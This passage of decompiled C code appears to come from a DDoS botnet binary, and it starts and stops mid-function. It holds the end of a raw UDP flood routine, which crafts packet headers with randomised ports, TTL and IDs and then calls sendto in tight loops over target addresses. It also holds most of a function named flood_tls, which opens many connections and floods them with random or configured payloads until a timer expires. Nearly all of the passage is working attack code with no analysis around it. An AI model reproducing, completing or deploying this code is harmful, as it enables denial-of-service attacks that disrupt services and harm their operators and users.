              local_668 = bVar2 + 0x40;
            }
            local_658 = htons(uVar26 - 0x14 & 0xffff);
            local_6c0 = 0;
            do {
              uVar26 = uVar7;
              if (iVar16 < 2) {
                uVar8 = *(undefined4 *)(param_1 + 4);
              }
              else {
                uVar8 = *(undefined4 *)(param_1 + 0x10b8 + local_6c0 * 4);
              }
              do {
                local_67c = uVar8;
                local_660 = uVar8;
                local_65a = htons(uVar26 & 0xffff);
                local_67e = htons(uVar26 & 0xffff);
                local_664 = FUN_00031de0(param_1 + 0x1108);
                uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar24 == 0) {
                  uVar24 = FUN_0004a714();
                  if ((uVar24 & 1) == 0) {
                    iVar10 = FUN_0004a714();
                    uVar24 = (iVar10 - (((int)((ulonglong)
                                               ((longlong)iVar10 * (longlong)DAT_00015410) >> 0x20)
                                         + iVar10 >> 0xf) - (iVar10 >> 0x1f)) * DAT_00015414) +
                             10000U & 0xffff;
                  }
                  else {
                    uVar9 = FUN_0004a714();
                    uVar24 = uVar9 & 0x3ff;
                    if ((int)uVar9 < 1) {
                      uVar24 = -(uVar9 * -0x400000 >> 0x16);
                    }
                    uVar24 = uVar24 + 0x400 & 0xffff;
                  }
                }
                local_65c = htons(uVar24);
                local_666 = FUN_0001b74c(local_670,0x14);
                local_656 = FUN_0001b7bc(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                uVar11 = sendto(iVar5,local_670,uVar12 + 0x1c,0x4000,&local_680,0x10);
                if (0 < (int)uVar30) {
                  uVar24 = uVar22;
                  if ((int)uVar22 < (int)uVar20) {
                    uVar11 = FUN_0004a714(uVar11);
                    FUN_00043da0(uVar11,(uVar20 + 1) - uVar22);
                    uVar24 = extraout_r1_00 + uVar22;
                  }
                  FUN_0004f504(uVar24);
                }
                uVar26 = uVar26 + 1;
              } while ((int)uVar26 <= (int)uVar21);
              local_6c0 = local_6c0 + 1;
            } while (iVar6 != local_6c0);
          } while (*(char *)(param_1 + 0x14) != '\0');
        }
      }
      else {
        uVar12 = FUN_000499e8(*(undefined4 *)(param_1 + 0x24));
        iVar1 = DAT_000153fc;
        cVar4 = *(char *)(param_1 + 0x28);
        uVar24 = extraout_r2;
        uVar26 = uVar12;
        if (cVar4 != ' ') {
          uVar24 = -1 << (uint)(byte)(0x20 - cVar4);
          uVar26 = uVar12 & uVar24;
          uVar24 = ~uVar24 | uVar12;
          uVar12 = local_6b0;
        }
        local_6b0 = uVar12;
        if (cVar4 != ' ') {
          local_6b0 = uVar24;
        }
        if (*(char *)(param_1 + 0x14) != '\0') {
          puVar23 = (undefined1 *)(DAT_000153fc + 0x14f4f);
          do {
            uVar34 = time(0);
            iVar10 = (int)((ulonglong)uVar34 >> 0x20);
            bVar32 = (uint)uVar34 < uVar17;
            if ((int)(iVar10 - (iVar19 + (uint)bVar32)) < 0 ==
                (SBORROW4(iVar10,iVar19) != SBORROW4(iVar10 - iVar19,(uint)bVar32))) break;
            uVar12 = uVar18;
            if (uVar18 != local_6a8) {
              uVar8 = FUN_0004a714();
              FUN_00043da0(uVar8,(1 - local_6a8) + uVar18);
              uVar12 = extraout_r1_01 + local_6a8;
            }
            uVar24 = DAT_000153e4;
            uVar9 = *(uint *)(param_1 + 0x102c);
            if ((int)uVar9 < 1) {
              if ((int)DAT_000153e4 <= (int)uVar12) {
                uVar12 = DAT_000153e4;
              }
              if (*(int *)(DAT_00015400 + 0x149ec) == 0) {
                puVar27 = (undefined1 *)(iVar1 + 0x14973);
                do {
                  uVar3 = FUN_0004a714();
                  puVar27 = puVar27 + 1;
                  *puVar27 = uVar3;
                } while (puVar23 != puVar27);
                *(undefined4 *)(DAT_00015404 + 0x14a30) = 1;
              }
              memcpy(auStack_654,DAT_00015408 + 0x14a40,uVar12);
            }
            else {
              if ((int)DAT_000153e4 <= (int)uVar9) {
                uVar9 = DAT_000153e4;
              }
              memcpy(auStack_654,param_1 + 0x29,uVar9);
              uVar12 = uVar9;
              if ((*(int *)(param_1 + 0x1c) != 0) &&
                 (uVar29 = (uint)*(ushort *)(param_1 + 0x16), (int)uVar9 < (int)uVar29)) {
                uVar12 = uVar29;
                if ((int)uVar24 <= (int)uVar29) {
                  uVar12 = uVar24;
                }
                if (*(int *)(param_1 + 0x10b4) == 0) {
                  if ((int)uVar9 < (int)uVar12) {
                    pcVar28 = local_670 + uVar9 + 0x1b;
                    iVar10 = 0;
                    do {
                      FUN_00043da0(iVar10,uVar9);
                      iVar10 = iVar10 + 1;
                      pcVar28 = pcVar28 + 1;
                      *pcVar28 = *(char *)(param_1 + 0x29 + extraout_r1_03);
                    } while (uVar12 - uVar9 != iVar10);
                  }
                }
                else if ((int)uVar9 < (int)uVar12) {
                  pcVar28 = local_670 + uVar9 + 0x1b;
                  do {
                    cVar4 = FUN_0004a714();
                    pcVar28 = pcVar28 + 1;
                    *pcVar28 = cVar4;
                  } while (auStack_654 + (uVar12 - 1) != pcVar28);
                }
              }
            }
            uVar29 = uVar12 + 0x1c;
            local_66e = htons(uVar29 & 0xffff);
            uVar9 = FUN_0004a714();
            uVar24 = uVar9 & DAT_000153f8;
            if ((int)uVar9 < 1) {
              uVar24 = -(-uVar9 & DAT_000153f8);
            }
            local_66c = htons(uVar24 - 0x4ccc & 0xffff);
            local_66a = 0;
            uVar24 = FUN_0004a714();
            if ((uVar24 & 1) == 0) {
              iVar10 = FUN_0004a714();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x80;
            }
            else {
              iVar10 = FUN_0004a714();
              bVar2 = (byte)iVar10 & 0x3f;
              if (iVar10 < 1) {
                bVar2 = -(-(byte)iVar10 & 0x3f);
              }
              local_668 = bVar2 + 0x40;
            }
            local_658 = htons((uVar29 & 0xffff) - 0x14 & 0xffff);
            uVar24 = DAT_0001540c;
            if (*(char *)(param_1 + 0x28) == ' ') {
              local_67c = FUN_00048330(uVar26);
              local_660 = local_67c;
              local_664 = FUN_00031de0(param_1 + 0x1108);
              uVar24 = (uint)*(ushort *)(param_1 + 0x20);
              if (uVar24 == 0) {
                uVar24 = FUN_0004a714();
                if ((uVar24 & 1) == 0) {
                  iVar10 = FUN_0004a714();
                  uVar24 = (iVar10 - DAT_00015414 *
                                     (((int)((ulonglong)((longlong)iVar10 * (longlong)DAT_00015410)
                                            >> 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f))) + 10000U
                           & 0xffff;
                }
                else {
                  uVar9 = FUN_0004a714();
                  uVar24 = uVar9 & DAT_0001540c;
                  if ((int)uVar9 < 1) {
                    uVar24 = -(-uVar9 & DAT_0001540c);
                  }
                  uVar24 = uVar24 + 0x400 & 0xffff;
                }
              }
              local_65c = htons(uVar24);
              local_666 = FUN_0001b74c(local_670,0x14);
              local_656 = FUN_0001b7bc(&local_65c,uVar12 + 8,local_664,local_660,0x11);
              uVar8 = sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
              if (1 < iVar16) {
                puVar31 = (undefined4 *)(param_1 + 0x10bc);
                local_6c0 = 1;
                uVar24 = uVar7;
                do {
                  do {
                    local_67c = *puVar31;
                    local_660 = local_67c;
                    local_65a = htons(uVar24 & 0xffff);
                    local_67e = htons(uVar24 & 0xffff);
                    local_664 = FUN_00031de0(param_1 + 0x1108);
                    uVar9 = (uint)*(ushort *)(param_1 + 0x20);
                    if (uVar9 == 0) {
                      uVar9 = FUN_0004a714();
                      if ((uVar9 & 1) == 0) {
                        iVar10 = FUN_0004a714();
                        uVar9 = (iVar10 - (((int)((ulonglong)
                                                  ((longlong)iVar10 * (longlong)DAT_00015410) >>
                                                 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                          DAT_00015414) + 10000U & 0xffff;
                      }
                      else {
                        uVar13 = FUN_0004a714();
                        uVar9 = uVar13 & 0x3ff;
                        if ((int)uVar13 < 1) {
                          uVar9 = -(uVar13 * -0x400000 >> 0x16);
                        }
                        uVar9 = uVar9 + 0x400 & 0xffff;
                      }
                    }
                    local_65c = htons(uVar9);
                    uVar24 = uVar24 + 1;
                    local_666 = FUN_0001b74c(local_670,0x14);
                    local_656 = FUN_0001b7bc(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                    uVar8 = sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                  } while ((int)uVar24 <= (int)uVar21);
                  local_6c0 = local_6c0 + 1;
                  puVar31 = puVar31 + 1;
                  uVar24 = uVar7;
                } while (local_6c0 < iVar6);
              }
LAB_0001507c:
              if (0 < (int)uVar30) {
                uVar12 = uVar22;
                if ((int)uVar22 < (int)uVar20) {
                  uVar8 = FUN_0004a714(uVar8);
                  FUN_00043da0(uVar8,(uVar20 + 1) - uVar22);
                  uVar12 = extraout_r1_04 + uVar22;
                }
                FUN_0004f504(uVar12);
              }
            }
            else {
              if (*(char *)(param_1 + 0x28) == '\x1f') {
                local_67c = FUN_00048330(uVar26);
                iVar10 = param_1 + 0x1108;
                local_660 = local_67c;
                local_664 = FUN_00031de0(iVar10);
                uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar24 == 0) {
                  uVar24 = FUN_0004a714();
                  if ((uVar24 & 1) == 0) {
                    iVar25 = FUN_0004a714();
                    uVar24 = (iVar25 - DAT_00015414 *
                                       (((int)((ulonglong)
                                               ((longlong)iVar25 * (longlong)DAT_00015410) >> 0x20)
                                         + iVar25 >> 0xf) - (iVar25 >> 0x1f))) + 10000U & 0xffff;
                  }
                  else {
                    uVar9 = FUN_0004a714();
                    uVar24 = uVar9 & DAT_0001540c;
                    if ((int)uVar9 < 1) {
                      uVar24 = -(-uVar9 & DAT_0001540c);
                    }
                    uVar24 = uVar24 + 0x400 & 0xffff;
                  }
                }
                htons(uVar24);
                FUN_0001b74c(local_670,0x14);
                iVar25 = uVar12 + 8;
                local_656 = FUN_0001b7bc(&local_65c,iVar25,local_664,local_660,0x11);
                sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                local_67c = FUN_00048330(local_6b0);
                local_660 = local_67c;
                local_664 = FUN_00031de0(iVar10);
                uVar12 = (uint)*(ushort *)(param_1 + 0x20);
                if (uVar12 == 0) {
                  uVar12 = FUN_0004a714();
                  if ((uVar12 & 1) == 0) {
                    iVar15 = FUN_0004a714();
                    uVar12 = (iVar15 - DAT_00015414 *
                                       (((int)((ulonglong)
                                               ((longlong)iVar15 * (longlong)DAT_00015410) >> 0x20)
                                         + iVar15 >> 0xf) - (iVar15 >> 0x1f))) + 10000U & 0xffff;
                  }
                  else {
                    uVar24 = FUN_0004a714();
                    uVar12 = uVar24 & DAT_0001540c;
                    if ((int)uVar24 < 1) {
                      uVar12 = -(-uVar24 & DAT_0001540c);
                    }
                    uVar12 = uVar12 + 0x400 & 0xffff;
                  }
                }
                local_65c = htons(uVar12);
                local_666 = FUN_0001b74c(local_670,0x14);
                local_656 = FUN_0001b7bc(&local_65c,iVar25,local_664,local_660,0x11);
                uVar8 = sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                if (1 < iVar16) {
                  puVar31 = (undefined4 *)(param_1 + 0x10bc);
                  local_6c0 = 1;
                  uVar12 = uVar7;
                  do {
                    do {
                      local_67c = *puVar31;
                      local_660 = local_67c;
                      local_65a = htons(uVar12 & 0xffff);
                      local_67e = htons(uVar12 & 0xffff);
                      local_664 = FUN_00031de0(iVar10);
                      uVar24 = (uint)*(ushort *)(param_1 + 0x20);
                      if (uVar24 == 0) {
                        uVar24 = FUN_0004a714();
                        if ((uVar24 & 1) == 0) {
                          iVar15 = FUN_0004a714();
                          uVar24 = (iVar15 - (((int)((ulonglong)
                                                     ((longlong)iVar15 * (longlong)DAT_00015410) >>
                                                    0x20) + iVar15 >> 0xf) - (iVar15 >> 0x1f)) *
                                             DAT_00015414) + 10000U & 0xffff;
                        }
                        else {
                          uVar9 = FUN_0004a714();
                          uVar24 = uVar9 & 0x3ff;
                          if ((int)uVar9 < 1) {
                            uVar24 = -(uVar9 * -0x400000 >> 0x16);
                          }
                          uVar24 = uVar24 + 0x400 & 0xffff;
                        }
                      }
                      local_65c = htons(uVar24);
                      uVar12 = uVar12 + 1;
                      local_666 = FUN_0001b74c(local_670,0x14);
                      local_656 = FUN_0001b7bc(&local_65c,iVar25,local_664,local_660,0x11);
                      uVar8 = sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                    } while ((int)uVar12 <= (int)uVar21);
                    local_6c0 = local_6c0 + 1;
                    puVar31 = puVar31 + 1;
                    uVar12 = uVar7;
                  } while (local_6c0 < iVar6);
                }
                goto LAB_0001507c;
              }
              if (uVar26 + 1 < local_6b0) {
                uVar9 = uVar26 + 1;
                do {
                  local_67c = FUN_00048330(uVar9);
                  local_660 = local_67c;
                  local_664 = FUN_00031de0(param_1 + 0x1108);
                  uVar13 = (uint)*(ushort *)(param_1 + 0x20);
                  if (uVar13 == 0) {
                    uVar13 = FUN_0004a714();
                    if ((uVar13 & 1) == 0) {
                      iVar10 = FUN_0004a714();
                      uVar13 = (iVar10 - (((int)((ulonglong)
                                                 ((longlong)iVar10 * (longlong)DAT_00015410) >> 0x20
                                                ) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                         DAT_00015414) + 10000U & 0xffff;
                    }
                    else {
                      uVar14 = FUN_0004a714();
                      uVar13 = uVar14 & uVar24;
                      if ((int)uVar14 < 1) {
                        uVar13 = -(-uVar14 & uVar24);
                      }
                      uVar13 = uVar13 + 0x400 & 0xffff;
                    }
                  }
                  local_65c = htons(uVar13);
                  uVar9 = uVar9 + 1;
                  local_666 = FUN_0001b74c(local_670,0x14);
                  local_656 = FUN_0001b7bc(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                  sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                } while (uVar9 < local_6b0);
              }
              if (1 < iVar16) {
                puVar31 = (undefined4 *)(param_1 + 0x10bc);
                local_6c0 = 1;
                uVar24 = uVar7;
                do {
                  do {
                    local_67c = *puVar31;
                    local_660 = local_67c;
                    local_65a = htons(uVar24 & 0xffff);
                    local_67e = htons(uVar24 & 0xffff);
                    local_664 = FUN_00031de0(param_1 + 0x1108);
                    uVar9 = (uint)*(ushort *)(param_1 + 0x20);
                    if (uVar9 == 0) {
                      uVar9 = FUN_0004a714();
                      if ((uVar9 & 1) == 0) {
                        iVar10 = FUN_0004a714();
                        uVar9 = (iVar10 - (((int)((ulonglong)
                                                  ((longlong)iVar10 * (longlong)DAT_00015410) >>
                                                 0x20) + iVar10 >> 0xf) - (iVar10 >> 0x1f)) *
                                          DAT_00015414) + 10000U & 0xffff;
                      }
                      else {
                        uVar13 = FUN_0004a714();
                        uVar9 = uVar13 & 0x3ff;
                        if ((int)uVar13 < 1) {
                          uVar9 = -(uVar13 * -0x400000 >> 0x16);
                        }
                        uVar9 = uVar9 + 0x400 & 0xffff;
                      }
                    }
                    local_65c = htons(uVar9);
                    uVar24 = uVar24 + 1;
                    local_666 = FUN_0001b74c(local_670,0x14);
                    local_656 = FUN_0001b7bc(&local_65c,uVar12 + 8,local_664,local_660,0x11);
                    sendto(iVar5,local_670,uVar29,0x4000,&local_680,0x10);
                  } while ((int)uVar24 <= (int)uVar21);
                  local_6c0 = local_6c0 + 1;
                  puVar31 = puVar31 + 1;
                  uVar24 = uVar7;
                } while (local_6c0 < iVar6);
              }
            }
          } while (*(char *)(param_1 + 0x14) != '\0');
        }
      }
    }
    close(iVar5);
  }
  return 0;
}

/* ==== flood_tls  @0x00013418 ==== */
void flood_tls(undefined4 *param_1)

{
  undefined8 uVar1;
  undefined1 uVar2;
  undefined2 uVar3;
  int iVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  int *piVar12;
  int extraout_r1;
  int extraout_r1_00;
  uint *puVar13;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int extraout_r1_05;
  int extraout_r1_06;
  int extraout_r1_07;
  uint *puVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  uint uVar21;
  uint uVar22;
  int iVar23;
  int iVar24;
  undefined1 *puVar25;
  int iVar26;
  uint uVar27;
  undefined1 *puVar28;
  char *pcVar29;
  char *pcVar30;
  bool bVar31;
  longlong lVar32;
  undefined8 uVar33;
  int local_9b0;
  char *local_9ac;
  int local_99c;
  uint local_994;
  uint local_990;
  int local_98c;
  undefined4 *local_988;
  uint local_974;
  uint local_96c;
  int local_958;
  int local_954;
  int local_950 [2];
  undefined8 local_948;
  uint local_940 [32];
  uint local_8c0 [2];
  undefined8 local_8b8;
  undefined4 local_840;
  int local_83c;
  undefined4 uStack_838;
  undefined4 uStack_834;
  uint uStack_40;
  
  iVar15 = param_1[0x4ed];
  if (0x3fff < iVar15) {
    iVar15 = 0x4000;
  }
  if (iVar15 < 1) {
    iVar15 = 1;
  }
  iVar4 = thunk_FUN_000472c4(0x10000);
  iVar5 = thunk_FUN_000472c4(0x100000);
  if (param_1[0x4ec] == 0) {
    if (iVar5 != 0 && iVar4 != 0) {
      local_9b0 = 0;
LAB_00013488:
      memset(iVar4,0xff,0x10000);
      uVar16 = (uint)*(ushort *)(param_1 + 6);
      local_958 = 0;
      if ((uVar16 == 0) && (uVar16 = (uint)*(ushort *)((int)param_1 + 0x16), uVar16 == 0)) {
        uVar16 = 0x20;
      }
      uVar17 = (uint)*(ushort *)((int)param_1 + 0x1a);
      local_974 = uVar16;
      local_96c = uVar16;
      if ((uVar17 != 0) && (local_974 = uVar17, local_96c = uVar17, uVar17 <= uVar16)) {
        local_974 = uVar16;
      }
      lVar32 = time(0);
      uVar17 = (uint)(lVar32 + (ulonglong)(uint)param_1[4]);
      iVar18 = (int)(lVar32 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar19 = param_1[0x43e];
      iVar26 = iVar19;
      if (iVar19 < 1) {
        iVar26 = 1;
      }
      iVar6 = FUN_00049a0c(*(undefined2 *)((int)param_1 + 2));
      if (iVar6 < (int)param_1[0x43f]) {
        iVar20 = param_1[0x43f] - iVar6;
      }
      else {
        iVar20 = 0;
      }
      iVar20 = iVar20 + 1;
      iVar23 = iVar20 * iVar26;
      if (iVar23 < 1) {
        iVar23 = 1;
      }
      if (param_1[0x4ef] != 0) {
        pcVar29 = (char *)FUN_000459d4(0x4000,1);
        uVar16 = param_1[0x40b];
        if ((int)uVar16 < 1) {
          local_988 = (undefined4 *)0;
        }
        else {
          memcpy(iVar5,(int)param_1 + 0x29,uVar16);
          local_988 = (undefined4 *)uVar16;
          if ((param_1[7] != 0) &&
             (uVar8 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar16 < (int)uVar8)) {
            if (param_1[0x42d] == 0) {
              puVar28 = (undefined1 *)(iVar5 + uVar16);
              do {
                FUN_00043da0((int)puVar28 - (int)(iVar5 + uVar16),uVar16);
                puVar25 = puVar28 + 1;
                *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_04);
                puVar28 = puVar25;
                local_988 = (undefined4 *)uVar8;
              } while ((undefined1 *)(uVar8 + iVar5) != puVar25);
            }
            else {
              puVar28 = (undefined1 *)(iVar5 + (uVar16 - 1));
              do {
                uVar2 = FUN_0004a714();
                puVar28 = puVar28 + 1;
                *puVar28 = uVar2;
              } while (puVar28 != (undefined1 *)(iVar5 + (uVar8 - 1)));
              local_988 = (undefined4 *)(uint)*(ushort *)((int)param_1 + 0x16);
            }
          }
        }
        uVar1 = DAT_00014028;
        local_994 = 0;
        local_990 = 0;
        local_99c = 0;
        iVar24 = 0;
LAB_00013c88:
        do {
          uVar33 = time(0);
          iVar7 = (int)((ulonglong)uVar33 >> 0x20);
          bVar31 = (uint)uVar33 < uVar17;
          if (((int)(iVar7 - (iVar18 + (uint)bVar31)) < 0 ==
               (SBORROW4(iVar7,iVar18) != SBORROW4(iVar7 - iVar18,(uint)bVar31))) ||
             (*(char *)(param_1 + 5) == '\0')) goto LAB_00014018;
          if (iVar24 < iVar15) {
            local_840 = *param_1;
            local_83c = param_1[1];
            uStack_838 = param_1[2];
            uStack_834 = param_1[3];
            uVar33 = FUN_00043da0(local_99c,iVar26);
            FUN_00043da0((int)uVar33,iVar20);
            if (iVar19 < 2) {
              local_83c = param_1[1];
            }
            else {
              local_83c = param_1[(int)((ulonglong)uVar33 >> 0x20) + 0x42e];
            }
            uVar3 = htons(iVar6 + extraout_r1_02 & 0xffff);
            local_840 = CONCAT22(uVar3,(undefined2)local_840);
            FUN_00043da0(local_99c + 1,iVar23);
            iVar7 = FUN_00013308(&local_840,param_1[0x4f3]);
            if (-1 < iVar7) {
              *(int *)(iVar4 + iVar24 * 4) = iVar7;
              iVar24 = iVar24 + 1;
              local_958 = iVar24;
            }
            memset(&local_840,0,0x80);
            local_99c = extraout_r1_03;
            if (0 < iVar24) goto LAB_00013d68;
LAB_0001400c:
            FUN_0004f504(1000);
          }
          else {
            memset(&local_840,0,0x80);
LAB_00013d68:
            puVar13 = (uint *)(iVar4 + -4);
            puVar14 = puVar13 + iVar24;
            iVar7 = 0;
            uVar16 = 0xffffffff;
            pcVar30 = pcVar29;
            do {
              puVar13 = puVar13 + 1;
              uVar8 = *puVar13;
              if (uVar8 != 0xffffffff) {
                if ((int)uVar16 < (int)uVar8) {
                  uVar16 = uVar8;
                }
                if (*pcVar30 == '\0') {
                  iVar7 = iVar7 + 1;
                  (&local_840)[uVar8 >> 5] = (&local_840)[uVar8 >> 5] | 1 << (uVar8 & 0x1f);
                }
              }
              pcVar30 = pcVar30 + 1;
            } while (puVar13 != puVar14);
            if (uVar16 == 0xffffffff) goto LAB_0001400c;
            if (iVar7 == 0) {
              FUN_0004f504(DAT_00014030);
LAB_00013de8:
              FUN_0004f160(local_8c0,0);
              if ((int)(uint)(local_8c0[0] == local_994) <=
                  (int)(local_8c0[1] - (local_990 + (local_8c0[0] < local_994)))) goto LAB_00013e14;
            }
            else {
              local_8c0[0] = 0;
              local_8c0[1] = 0;
              local_8b8 = uVar1;
              iVar7 = FUN_0004aa14(uVar16 + 1,0,&local_840,0,local_8c0);
              if (iVar7 < 1) goto LAB_00013de8;
              iVar7 = 0;
              do {
                while( true ) {
                  uVar16 = *(uint *)(iVar4 + iVar7 * 4);
                  if ((uVar16 == 0xffffffff) ||
                     (((uint)(&local_840)[uVar16 >> 5] >> (uVar16 & 0x1f) & 1) == 0)) break;
                  local_940[0] = 4;
                  FUN_00048248(uVar16,1,4,local_950,local_940);
                  if (local_950[0] == 0) {
                    if (pcVar29[iVar7] == '\0') {
                      pcVar29[iVar7] = '\x01';
                      if (local_9b0 == 0) {
                        if (local_988 != (undefined4 *)0x0) {
                          send(uVar16,iVar5,local_988,0x4000);
                        }
                      }
                      else {
                        iVar24 = *(int *)(local_9b0 + iVar7 * 4);
                        if (iVar24 == 0) {
                          iVar24 = FUN_0003178c(uVar16,0,param_1[0x4eb]);
                          if (iVar24 == 0) goto LAB_00014054;
                          *(int *)(local_9b0 + iVar7 * 4) = iVar24;
                        }
                        if (local_988 != (undefined4 *)0x0) {
                          FUN_00031828(iVar24,iVar5,local_988);
                        }
                      }
                    }
                    iVar7 = iVar7 + 1;
                  }
                  else {
LAB_00014054:
                    FUN_000131ac(iVar4,local_9b0,pcVar29,iVar7,&local_958);
                  }
                  iVar24 = local_958;
                  if (local_958 <= iVar7) goto LAB_00013fc0;
                }
                iVar7 = iVar7 + 1;
              } while (iVar7 < iVar24);
LAB_00013fc0:
              FUN_0004f160(local_8c0,0);
              if ((int)(uint)(local_8c0[0] == local_994) <=
                  (int)(local_8c0[1] - (local_990 + (local_8c0[0] < local_994)))) {
                if (iVar24 < 1) {
                  local_994 = local_8c0[0];
                  local_990 = local_8c0[1];
                }
                else {
LAB_00013e14:
                  iVar7 = 0;
                  do {
                    while (iVar9 = FUN_00049a20(*(undefined4 *)(iVar4 + iVar7 * 4),local_940,1,0x42)
                          , iVar9 != 0) {
                      iVar7 = iVar7 + 1;
                      if (iVar24 <= iVar7) {
                        local_994 = local_8c0[0];
                        local_990 = local_8c0[1];
                        goto LAB_00013c88;
                      }
                    }
                    FUN_000131ac(iVar4,local_9b0,pcVar29,iVar7,&local_958);
                    iVar24 = local_958;
                  } while (iVar7 < local_958);
                  local_994 = local_8c0[0];
                  local_990 = local_8c0[1];
                }
              }
            }
          }
        } while( true );
      }
      if (param_1[0x4f4] == 0) {
        local_9ac = (char *)0x0;
      }
      else {
        local_9ac = (char *)FUN_000459d4(0x4000,1);
      }
      uVar1 = DAT_000138d8;
      local_99c = 0;
      local_990 = 0;
      local_98c = 0;
      iVar24 = 0;
LAB_0001358c:
      do {
        uVar33 = time(0);
        iVar7 = (int)((ulonglong)uVar33 >> 0x20);
        bVar31 = (uint)uVar33 < uVar17;
        if (((int)(iVar7 - (iVar18 + (uint)bVar31)) < 0 ==
             (SBORROW4(iVar7,iVar18) != SBORROW4(iVar7 - iVar18,(uint)bVar31))) ||
           (*(char *)(param_1 + 5) == '\0')) goto LAB_000139e8;
        if (iVar24 < iVar15) {
          local_840 = *param_1;
          local_83c = param_1[1];
          uStack_838 = param_1[2];
          uStack_834 = param_1[3];
          uVar33 = FUN_00043da0(local_99c,iVar26);
          FUN_00043da0((int)uVar33,iVar20);
          if (iVar19 < 2) {
            local_83c = param_1[1];
          }
          else {
            local_83c = param_1[(int)((ulonglong)uVar33 >> 0x20) + 0x42e];
          }
          uVar3 = htons(iVar6 + extraout_r1 & 0xffff);
          local_840 = CONCAT22(uVar3,(undefined2)local_840);
          FUN_00043da0(local_99c + 1,iVar23);
          iVar7 = FUN_00013308(&local_840,param_1[0x4f3]);
          local_99c = extraout_r1_00;
          if (-1 < iVar7) {
            *(int *)(iVar4 + iVar24 * 4) = iVar7;
            local_958 = iVar24 + 1;
          }
        }
        memset(local_940,0,0x80);
        memset(local_8c0,0,0x80);
        puVar14 = (uint *)(iVar4 + -4);
        uVar8 = 0xffffffff;
        pcVar29 = local_9ac;
        do {
          puVar14 = puVar14 + 1;
          uVar21 = *puVar14;
          puVar13 = (uint *)(uVar21 & 0x1f);
          if (uVar21 != 0xffffffff) {
            uVar22 = 1 << (int)puVar13;
            uVar27 = uVar21 >> 5;
            puVar13 = &uStack_40 + uVar27;
            if ((param_1[0x4f4] == 0) || (*pcVar29 == '\0')) {
              puVar13 = (uint *)(local_8c0[uVar27] | uVar22);
              local_8c0[uVar27] = (uint)puVar13;
            }
            else {
              local_940[uVar27] = local_940[uVar27] | uVar22;
            }
            if ((int)uVar8 < (int)uVar21) {
              uVar8 = uVar21;
            }
          }
          pcVar29 = pcVar29 + 1;
        } while ((uint *)(iVar4 + iVar15 * 4 + -4) != puVar14);
        if (uVar8 == 0xffffffff) {
          FUN_0004f504(1000);
          iVar24 = local_958;
        }
        else {
          if (param_1[0x4f4] != 0) {
            puVar13 = local_940;
          }
          iVar24 = 0;
          if (param_1[0x4f4] == 0) {
            puVar13 = (uint *)0x0;
          }
          local_950[0] = 0;
          local_950[1] = 0;
          local_948 = uVar1;
          iVar7 = FUN_0004aa14(uVar8 + 1,puVar13,local_8c0,0,local_950);
          if (0 < iVar7) {
            iVar7 = (1 - uVar16) + local_974;
            do {
              while( true ) {
                local_988 = &local_840;
                uVar8 = *(uint *)(iVar4 + iVar24 * 4);
                iVar9 = iVar24 * 4;
                if (uVar8 != 0xffffffff) break;
LAB_0001389c:
                iVar24 = iVar24 + 1;
LAB_000138a0:
                if (iVar15 <= iVar24) goto LAB_00013774;
              }
              if (((param_1[0x4f4] != 0) && (local_9ac[iVar24] != '\0')) &&
                 ((local_940[uVar8 >> 5] >> (uVar8 & 0x1f) & 1) != 0)) {
                iVar10 = FUN_00049a20(uVar8,local_988,0x800,0x40);
                if (iVar10 < 1) {
                  if (iVar10 != 0) {
LAB_00014198:
                    piVar12 = (int *)FUN_00045598();
                    if (*piVar12 == 0xb) goto LAB_0001389c;
                  }
                  goto LAB_000139a8;
                }
                uVar21 = param_1[0x40b];
                if ((int)uVar21 < 1) {
                  uVar27 = uVar16;
                  if (uVar16 < local_96c) {
                    uVar11 = FUN_0004a714();
                    FUN_00043da0(uVar11,iVar7);
                    uVar27 = extraout_r1_06 + uVar16;
                    if ((int)uVar27 < 1) goto LAB_00013bb0;
                  }
                  puVar28 = (undefined1 *)(iVar5 + -1);
                  do {
                    uVar2 = FUN_0004a714();
                    puVar25 = puVar28 + (2 - iVar5);
                    puVar28 = puVar28 + 1;
                    *puVar28 = uVar2;
                  } while ((int)puVar25 < (int)uVar27);
                }
                else {
                  memcpy(iVar5,(int)param_1 + 0x29,uVar21);
                  uVar27 = uVar21;
                  if ((param_1[7] != 0) &&
                     (uVar22 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar21 < (int)uVar22)) {
                    if (param_1[0x42d] == 0) {
                      puVar28 = (undefined1 *)(iVar5 + uVar21);
                      do {
                        FUN_00043da0((int)puVar28 - (int)(iVar5 + uVar21),uVar21);
                        puVar25 = puVar28 + 1;
                        *puVar28 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_07);
                        puVar28 = puVar25;
                        uVar27 = uVar22;
                      } while ((undefined1 *)(uVar22 + iVar5) != puVar25);
                    }
                    else {
                      puVar28 = (undefined1 *)(iVar5 + (uVar21 - 1));
                      do {
                        uVar2 = FUN_0004a714();
                        puVar28 = puVar28 + 1;
                        *puVar28 = uVar2;
                      } while ((undefined1 *)(iVar5 + (uVar22 - 1)) != puVar28);
                      uVar27 = (uint)*(ushort *)((int)param_1 + 0x16);
                    }
                  }
                }
LAB_00013bb0:
